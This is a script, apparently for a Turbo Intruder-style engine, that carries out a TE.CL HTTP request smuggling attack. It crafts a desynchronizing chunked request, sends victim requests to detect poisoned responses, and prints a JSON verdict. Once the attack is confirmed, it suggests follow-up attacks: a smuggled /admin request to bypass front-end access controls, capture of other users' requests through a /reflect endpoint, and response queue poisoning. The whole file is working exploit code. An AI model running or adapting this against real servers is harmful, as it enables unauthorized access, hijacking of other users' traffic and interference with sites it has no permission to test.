// TE.CL request smuggling (HTTP Request Smuggler TE-CL): target.req as for smuggle-cl-te. The smuggled request (base_input, default a unique 404 GET) becomes a chunk the Content-Length does not cover; 5 rounds of that attack then 6 plain copies; confirmed only when 3 answered baselines agree, the follow-up carries the prefix path's control answer twice, and a no-prefix control stays clean; otherwise open with the reason. Prints one JSON verdict line with next and uses.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 1, resume_ssl: false, timeout: 10, pipeline: false, max_retries_per_request: 0 });
    let head_len = target.req.index_of("\r\n\r\n") + 4;
    let head = target.req.sub_string(0, head_len);
    let length = regex_find("Content-Length: [0-9]+", head);
    if length == () || target.req.sub_string(head_len) != "0\r\n\r\n" { throw "smuggle-te-cl: target.req needs a Content-Length header and the body 0\\r\\n\\r\\n"; }
    let prefix = if target.base_input == "" { default_prefix() } else { target.base_input };
    if !prefix.contains("\r") { prefix.replace("\n", "\r\n"); }
    let size = prefix.len().to_hex();
    head.replace(length, "Content-Length: " + (size.len() + 2));
    let attack = head + size + "\r\n" + prefix + "\r\n0\r\n\r\n";
    let sent = 0;
    let base = ();
    let base_ok = 0;
    let base_agree = true;
    let odd = "";
    for i in 0..3 {
        let b = engine.send(target.req, (), #{ label: "baseline" });
        sent += 1;
        if !is_answered(b) {
            if odd == "" { odd = "baseline request failed or answered " + b.status + " (" + b.error + ")"; }
        } else if base == () {
            base = b;
            base_ok = 1;
        } else {
            base_ok += 1;
            if !same_answer(base, b) { base_agree = false; }
        }
    }
    if base_ok < 3 || !base_agree {
        let why = if base_ok < 3 { "fewer than 3 answered baselines" } else { "the 3 baselines do not agree (changing page or rate limit)" };
        finish(engine, "open", why + (if odd != "" { "; " + odd } else { "" }), sent, 0, base_ok);
        return;
    }
    let proof = engine.send(proof_request(prefix), (), #{ label: "proof control" });
    sent += 1;
    if !is_answered(proof) || same_answer(proof, base) {
        finish(engine, "open", "the direct request for the smuggled path did not answer distinctly from the baseline", sent, 0, base_ok);
        return;
    }
    for i in 0..2 {
        let c = engine.send(target.req, (), #{ label: "control" });
        sent += 1;
        if !is_answered(c) || !same_answer(c, base) {
            odd = "the control with the same shape but without the prefix did not stay clean";
        }
    }
    if odd != "" {
        finish(engine, "open", odd, sent, 0, base_ok);
        return;
    }
    engine.set_state("proof", proof);
    engine.set_state("sent", sent);
    engine.set_state("hits", 0);
    engine.set_state("noise", "");
    for turn in 0..5 {
        engine.queue(attack, (), #{ label: "attack", fix_content_length: false });
        sleep(30);
        for i in 0..4 {
            engine.queue(target.req, (), #{ label: "victim" });
        }
        sleep(20);
    }
    engine.complete();
    let hits = engine.state("hits");
    let noise = engine.state("noise");
    let total = engine.state("sent");
    let verdict = if hits >= 2 {
        "confirmed"
    } else if noise != "" {
        "open"
    } else if hits == 1 {
        "open"
    } else {
        "not_shown"
    };
    let reason = if verdict == "confirmed" {
        "victim follow-up carried the prefix's control answer " + hits + " times; baselines agree and the no-prefix control is clean"
    } else if noise != "" {
        noise
    } else if hits == 1 {
        "only one victim row carried the prefix proof; it did not repeat twice"
    } else {
        "no victim response matched the prefix's control answer"
    };
    finish(engine, verdict, reason, total, hits, base_ok);
}
fn handle_response(req, interesting) {
    let engine = req.engine;
    engine.set_state("sent", engine.state("sent") + 1);
    if req.label == "victim" {
        if !is_answered(req) {
            if engine.state("noise") == "" { engine.set_state("noise", "victim request failed or answered " + req.status + " (" + req.error + ")"); }
        } else {
            let proof = engine.state("proof");
            if proof != () && same_answer(req, proof) {
                req.label = "victim";
                table.add(req);
                engine.set_state("hits", engine.state("hits") + 1);
            }
        }
    } else if req.label == "attack" {
        if !is_answered(req) && engine.state("noise") == "" { engine.set_state("noise", "attack request error: " + req.error + " status " + req.status); }
    }
}
fn is_answered(r) { r.status != 0 && r.error == () && r.status != 429 && r.status != 503 }
fn same_answer(a, b) {
    a.status == b.status
        && atk_mask(http_body(a.response)) == atk_mask(http_body(b.response))
        && atk_mask(atk_location(a.response)) == atk_mask(atk_location(b.response))
}
fn header_lines(req) {
    let out = [];
    let sep = req.index_of("\r\n\r\n");
    let head = if sep >= 0 { req.sub_string(0, sep) } else { req };
    let lines = head.split("\r\n");
    for i in 0..lines.len() {
        if i > 0 && lines[i].contains(":") { out.push(lines[i]); }
    }
    out
}
fn header_name(line) {
    let i = line.index_of(":");
    if i <= 0 { "" } else { line.sub_string(0, i).trim().to_lower() }
}
fn header_value(line) {
    let i = line.index_of(":");
    if i < 0 { "" } else { line.sub_string(i + 1).trim() }
}
fn proof_request(prefix) {
    let pline = prefix.split("\r\n")[0];
    let pparts = pline.split(" ");
    let tline = target.req.split("\r\n")[0];
    let tparts = tline.split(" ");
    let method = if pparts.len() > 0 && pparts[0] != "" { pparts[0] } else if tparts.len() > 0 { tparts[0] } else { "GET" };
    let path = if pparts.len() > 1 { pparts[1] } else if tparts.len() > 1 { tparts[1] } else { "/" };
    let merged = #{};
    for line in header_lines(target.req) {
        let n = header_name(line);
        if n != "" && n != "content-length" && n != "transfer-encoding" { merged[n] = line; }
    }
    for line in header_lines(prefix) {
        let n = header_name(line);
        if n != "" { merged[n] = line; }
    }
    let head = method + " " + path + " HTTP/1.1";
    for n in merged.keys() { head += "\r\n" + merged[n]; }
    let body = "";
    let psep = prefix.index_of("\r\n\r\n");
    if psep >= 0 { body = prefix.sub_string(psep + 4); }
    let has_cl = false;
    let cl = 0;
    for n in merged.keys() {
        if n == "content-length" { has_cl = true; cl = parse_int(header_value(merged[n])); }
    }
    if has_cl && cl > body.len() {
        for i in 0..(cl - body.len()) { body += "x"; }
    }
    head + "\r\n\r\n" + body
}
fn request_for(method, path, host, cl) {
    method + " " + path + " HTTP/1.1\r\nHost: " + host + "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + cl + "\r\n\r\nx=1"
}
fn default_prefix() {
    request_for("GET", "/fjn404" + randstr(8, true), host(), "15")
}
fn host() {
    let h = if target.endpoint.contains("://") { target.endpoint.split("://")[1] } else { "localhost" };
    let cut = -1;
    for ch in ["/", "?", "#"] {
        let i = h.index_of(ch);
        if i >= 0 && (cut < 0 || i < cut) { cut = i; }
    }
    if cut >= 0 { h = h.sub_string(0, cut); }
    h
}
fn next_call(example, request, prefix) {
    let o = #{ example: example, request: request, base_input: prefix };
    if target.endpoint != "" { o.endpoint = target.endpoint; }
    o
}
fn finish(engine, verdict, reason, sent, hits, baselines) {
    let h = host();
    let next = next_call("smuggle-te-cl", target.req, default_prefix());
    let uses = [];
    if verdict == "confirmed" {
        uses.push(#{ name: "bypass", intruder: next_call("smuggle-te-cl", target.req, request_for("GET", "/admin", "localhost", "15")) });
        uses.push(#{ name: "reflect", intruder: next_call("smuggle-te-cl", target.req, request_for("POST", "/reflect", h, "" + target.req.len())) });
        uses.push(#{ name: "queue", intruder: next_call("smuggle-te-cl", target.req, request_for("GET", "/fjn404q" + randstr(8, true), h, "15")) });
    }
    print(json_encode(#{
        verdict: verdict, class: "TE.CL", reason: reason, sent: sent, hits: hits,
        baselines: baselines, unsent: [],
        next: if verdict == "confirmed" { next } else { () },
        uses: uses
    }));
}
